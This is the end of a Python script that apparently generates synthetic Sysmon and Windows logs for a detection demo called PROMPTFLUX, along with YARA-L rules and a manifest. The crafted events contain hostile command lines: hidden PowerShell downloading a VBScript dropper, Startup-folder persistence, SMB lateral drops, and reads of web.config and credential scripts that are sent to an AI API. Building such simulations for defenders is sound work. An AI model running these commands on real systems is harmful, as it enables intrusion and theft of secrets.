        for _, xml_line in winevt_records:
            f.write(xml_line + "\n")

    # 8. EVENTS/WINDOWS_SYSMON.log (Chronologically ordered crafted attack chain + clean host background telemetry)
    def sysmon_xml(dt_s: datetime, micros: int, erid: int, eid: int, fields: list) -> tuple:
        ts_z = fmt_iso_z(dt_s, micros)
        utc_s = f"{dt_s.strftime('%Y-%m-%d %H:%M:%S')}.{micros // 1000:03d}"
        data_xml = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in [("RuleName", "-"), ("UtcTime", utc_s)] + fields)
        xml = (
            f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            f'<System><Provider Name="Microsoft-Windows-Sysmon" Guid="{{5770385f-c22a-43e0-bf4c-06f5698ffbd9}}"/>'
            f"<EventID>{eid}</EventID><Version>5</Version><Level>4</Level><Task>{eid}</Task><Opcode>0</Opcode>"
            f'<Keywords>0x8000000000000000</Keywords><TimeCreated SystemTime="{ts_z}"/>'
            f"<EventRecordID>{erid}</EventRecordID><Correlation/>"
            f'<Execution ProcessID="2408" ThreadID="2668"/><Channel>Microsoft-Windows-Sysmon/Operational</Channel>'
            f"<Computer>{web_host}</Computer><Security UserID=\"S-1-5-18\"/></System>"
            f"<EventData>{data_xml}</EventData></Event>"
        )
        return (dt_s.replace(microsecond=micros), xml)

    pguid_w3wp = f"{{1603cedc-d5f2-67c8-0001-00{salt.lower()}6400}}"
    pguid_ps = f"{{1603cedc-d602-67c8-0002-00{salt.lower()}6400}}"
    pguid_wscript = f"{{1603cedc-d673-67c8-5800-00{salt.lower()}6400}}"
    pguid_dropper = f"{{1603cedc-40d9-681f-6501-00{salt.lower()}6400}}"
    pguid_net = f"{{1603cedc-4110-681f-6600-00{salt.lower()}6400}}"
    q_user = f"{web_host}\\{local_user}"

    crafted_sysmon = [
        # Stage 1: w3wp.exe -> powershell.exe downloads initial ScreenRec VBScript dropper
        sysmon_xml(
            t0 + timedelta(seconds=4),
            114562,
            99001,
            1,
            [
                ("ProcessGuid", pguid_ps),
                ("ProcessId", "4120"),
                ("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                (
                    "CommandLine",
                    f'"powershell.exe" -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Invoke-WebRequest -Uri \'http://{DROPPER_MIRROR_HOST}/dl/{stage1_vbs_name}\' -OutFile \'C:\\Users\\{local_user}\\Desktop\\{stage1_vbs_name}\'"',
                ),
                ("CurrentDirectory", "C:\\Windows\\system32\\inetsrv\\"),
                ("User", q_user),
                ("IntegrityLevel", "Medium"),
                ("Hashes", "SHA256=6D789510E54C8C21966C06EF7E6E59A6F72739DB1ACBF80766B202395C60C895"),
                ("ParentProcessGuid", pguid_w3wp),
                ("ParentProcessId", "1024"),
                ("ParentImage", "C:\\Windows\\System32\\inetsrv\\w3wp.exe"),
                ("ParentCommandLine", 'c:\\windows\\system32\\inetsrv\\w3wp.exe -ap "FintechPortalPool" -v "v4.0" -l "webengine4.dll"'),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(seconds=5),
            412100,
            99002,
            3,
            [
                ("ProcessGuid", pguid_ps),
                ("ProcessId", "4120"),
                ("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                ("User", q_user),
                ("Protocol", "tcp"),
                ("Initiated", "true"),
                ("SourceIsIpv6", "false"),
                ("SourceIp", web_ip),
                ("SourceHostname", web_host),
                ("SourcePort", "51204"),
                ("DestinationIsIpv6", "false"),
                ("DestinationIp", DROPPER_MIRROR_IP),
                ("DestinationHostname", DROPPER_MIRROR_HOST),
                ("DestinationPort", "80"),
                ("DestinationPortName", "http"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(seconds=7),
            442110,
            99003,
            11,
            [
                ("ProcessGuid", pguid_ps),
                ("ProcessId", "4120"),
                ("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                ("TargetFilename", f"C:\\Users\\{local_user}\\Desktop\\{stage1_vbs_name}"),
                ("CreationUtcTime", fmt_sysmon_utc(t0 + timedelta(seconds=7), 440)),
                ("User", q_user),
                ("Hashes", f"SHA256={GTI_INITIAL_VBS_SHA256}"),
            ],
        ),
        # Stage 2: wscript.exe (PID 5740) launches FIRST, then queries Gemini, writes Startup persistence, and drops Temp exe
        sysmon_xml(
            t_wscript_launch,
            139194,
            99100,
            1,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("CommandLine", f'C:\\Windows\\System32\\WScript.exe "C:\\Users\\{local_user}\\Desktop\\{stage1_vbs_name}"'),
                ("CurrentDirectory", f"C:\\Users\\{local_user}\\Desktop\\"),
                ("User", q_user),
                ("IntegrityLevel", "Medium"),
                ("Hashes", "SHA256=F1EFB0FDDC156E4C61C5F78A54700E4E7984D55D1AD2AF9E638B5AD7FD4F20F8"),
                ("ParentProcessGuid", pguid_ps),
                ("ParentProcessId", "4120"),
                ("ParentImage", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                ("ParentCommandLine", '"powershell.exe" -ExecutionPolicy Bypass -WindowStyle Hidden'),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=2),
            114562,
            99101,
            3,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("User", q_user),
                ("Protocol", "tcp"),
                ("Initiated", "true"),
                ("SourceIp", web_ip),
                ("SourceHostname", web_host),
                ("SourcePort", "51302"),
                ("DestinationIp", GEMINI_IPS[0]),
                ("DestinationHostname", GEMINI_HOST),
                ("DestinationPort", "443"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=7),
            442110,
            99102,
            11,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("TargetFilename", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\thinking_robot_log.txt"),
                ("User", q_user),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=12),
            882194,
            99103,
            11,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                (
                    "TargetFilename",
                    f"C:\\Users\\{local_user}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{startup_vbs_name}",
                ),
                ("User", q_user),
                ("Hashes", f"SHA256={rewritten_vbs_sha256}"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=43),
            733256,
            99104,
            11,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("TargetFilename", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("User", q_user),
                ("Hashes", f"SHA256={dropper_exe_sha256}"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=45),
            421687,
            99105,
            29,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("TargetFilename", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("User", q_user),
                ("Hashes", f"SHA256={dropper_exe_sha256}"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=1, seconds=47),
            275566,
            99106,
            1,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("CommandLine", f'"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"'),
                ("CurrentDirectory", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\"),
                ("User", q_user),
                ("IntegrityLevel", "Medium"),
                ("Hashes", f"SHA256={dropper_exe_sha256}"),
                ("ParentProcessGuid", pguid_wscript),
                ("ParentProcessId", "5740"),
                ("ParentImage", "C:\\Windows\\System32\\wscript.exe"),
                ("ParentCommandLine", f'C:\\Windows\\System32\\WScript.exe "C:\\Users\\{local_user}\\Desktop\\{stage1_vbs_name}"'),
            ],
        ),
        # Heartbeats 2 & 3
        sysmon_xml(
            t0 + timedelta(minutes=3, seconds=2),
            114562,
            99107,
            3,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("User", q_user),
                ("Protocol", "tcp"),
                ("Initiated", "true"),
                ("SourceIp", web_ip),
                ("SourceHostname", web_host),
                ("SourcePort", "51441"),
                ("DestinationIp", GEMINI_IPS[1]),
                ("DestinationHostname", GEMINI_HOST),
                ("DestinationPort", "443"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=3, seconds=7),
            442110,
            99108,
            11,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("TargetFilename", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\thinking_robot_log.txt"),
                ("User", q_user),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=5, seconds=2),
            114562,
            99109,
            3,
            [
                ("ProcessGuid", pguid_wscript),
                ("ProcessId", "5740"),
                ("Image", "C:\\Windows\\System32\\wscript.exe"),
                ("User", q_user),
                ("Protocol", "tcp"),
                ("Initiated", "true"),
                ("SourceIp", web_ip),
                ("SourceHostname", web_host),
                ("SourcePort", "51556"),
                ("DestinationIp", GEMINI_IPS[2]),
                ("DestinationHostname", GEMINI_HOST),
                ("DestinationPort", "443"),
            ],
        ),
        # Stage 3: SMB discovery & lateral VBScript drop to CYM-FIN-FILE01
        sysmon_xml(
            t0 + timedelta(minutes=5, seconds=34),
            114562,
            99201,
            1,
            [
                ("ProcessGuid", pguid_net),
                ("ProcessId", "6200"),
                ("Image", "C:\\Windows\\System32\\net.exe"),
                ("CommandLine", f'"net" view \\\\{file_fqdn} /all'),
                ("User", q_user),
                ("ParentProcessGuid", pguid_dropper),
                ("ParentProcessId", "5888"),
                ("ParentImage", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=5, seconds=47),
            442110,
            99202,
            11,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("TargetFilename", f"\\\\{file_fqdn}\\Shared\\Engineering\\{lateral_vbs_name}"),
                ("User", q_user),
            ],
        ),
        # Stage 4: Local credential & cross-BU bridge secret reads sent to Gemini (blocked by Model Armor SDP)
        sysmon_xml(
            t0 + timedelta(minutes=7, seconds=27),
            114562,
            99301,
            1,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("CommandLine", '"type" "C:\\inetpub\\wwwroot\\web.config"'),
                ("User", q_user),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=7, seconds=34),
            442110,
            99302,
            3,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("User", q_user),
                ("Protocol", "tcp"),
                ("Initiated", "true"),
                ("SourceIp", web_ip),
                ("SourceHostname", web_host),
                ("SourcePort", "51889"),
                ("DestinationIp", GEMINI_IPS[0]),
                ("DestinationHostname", GEMINI_HOST),
                ("DestinationPort", "443"),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=9, seconds=7),
            114562,
            99303,
            1,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("CommandLine", f'"type" "C:\\Users\\{local_user}\\Documents\\Fintech_Dispute_Mesh_Overview.pdf"'),
                ("User", q_user),
            ],
        ),
        sysmon_xml(
            t0 + timedelta(minutes=12, seconds=12),
            114562,
            99304,
            1,
            [
                ("ProcessGuid", pguid_dropper),
                ("ProcessId", "5888"),
                ("Image", f"C:\\Users\\{local_user}\\AppData\\Local\\Temp\\{dropper_exe_name}"),
                ("CommandLine", f'"type" "C:\\Users\\{local_user}\\Desktop\\scripts\\gcp_auth_handler.py"'),
                ("User", q_user),
            ],
        ),
    ]

    bg_sysmon = scrub_and_remap_background_sysmon(
        os.path.join(LEGACY_DIR, "EVENTS", "WINDOWS_SYSMON.log"),
        t0,
        web_host,
        local_user,
        win_sid,
        dropper_exe_name,
        stage1_vbs_name,
    )
    bg_sysmon = [(dt_b, line_b.replace("__WEB_IP__", web_ip)) for dt_b, line_b in bg_sysmon]

    all_sysmon = crafted_sysmon + bg_sysmon
    all_sysmon.sort(key=lambda x: x[0])

    with open(os.path.join(evt_dir, "WINDOWS_SYSMON.log"), "w", encoding="utf-8") as f:
        for _, xml_line in all_sysmon:
            f.write(xml_line + "\n")

    # 9. Copy & enrich YARA-L rules
    for rname in ("demoverse_PROMPTFLUX_Composite_Thinking_Robot", "demoverse_Suspicious_Wscript_Dropper_Spreader"):
        with open(os.path.join(LEGACY_RULES_DIR, rname), "r", encoding="utf-8") as rf:
            rtxt = rf.read()
        with open(os.path.join(rules_dir, f"{rname}.yaral"), "w", encoding="utf-8") as wf:
            wf.write(rtxt)

    manifest = {
        "use_case_id": "PROMPTFLUX",
        "cycle": cycle,
        "soar_environment": bu["soar_environment"],
        "siem_namespace": bu["siem_namespace"],
        "playhead_start": fmt_iso_z(t0),
        "playhead_end": fmt_iso_z(t0 + timedelta(minutes=12, seconds=15)),
        "duration_minutes": 13,
        "active_web_host": web_host,
        "active_web_ip": web_ip,
        "lateral_file_host": file_host,
        "lateral_file_ip": file_ip,
        "sql_host": sql_asset["hostname"],
        "gcp_project_id": proj_id,
        "service_accounts": [sa_portal_email, sa_vertex_email],
        "local_windows_user": f"{web_host}\\{local_user}",
        "local_windows_sid": win_sid,
        "salted_artifacts": {
            "stage1_vbs": stage1_vbs_name,
            "startup_vbs": startup_vbs_name,
            "dropper_exe": dropper_exe_name,
            "lateral_vbs": lateral_vbs_name,
        },
        "counts": {
            "GCP_COMPUTE_CONTEXT": len(compute_records),
            "GCP_IAM_CONTEXT": len(iam_records),
            "UDM_ENTITY_CONTEXT": len(udm_entities),
            "GCP_LOADBALANCING": 1,
            "IIS": 1,
            "GCP_DNS": len(dns_specs),
            "GCP_VPC_FLOW": len(vpc_specs),
            "GCP_CLOUDAUDIT": len(ca_records),
            "WINEVTLOG": len(winevt_records),
            "WINDOWS_SYSMON": len(all_sysmon),
        },
    }
    with open(os.path.join(out_root, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    print(f"Compiled PROMPTFLUX cycle_{cycle:02d} -> {out_root}")
    print("  Counts:", json.dumps(manifest["counts"]))


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--cycle", type=int, default=1)
    parser.add_argument("--base-time", type=str, default="2026-11-03T15:14:58Z")
    args = parser.parse_args()
    compile_promptflux(args.cycle, args.base_time)


if __name__ == "__main__":
    main()
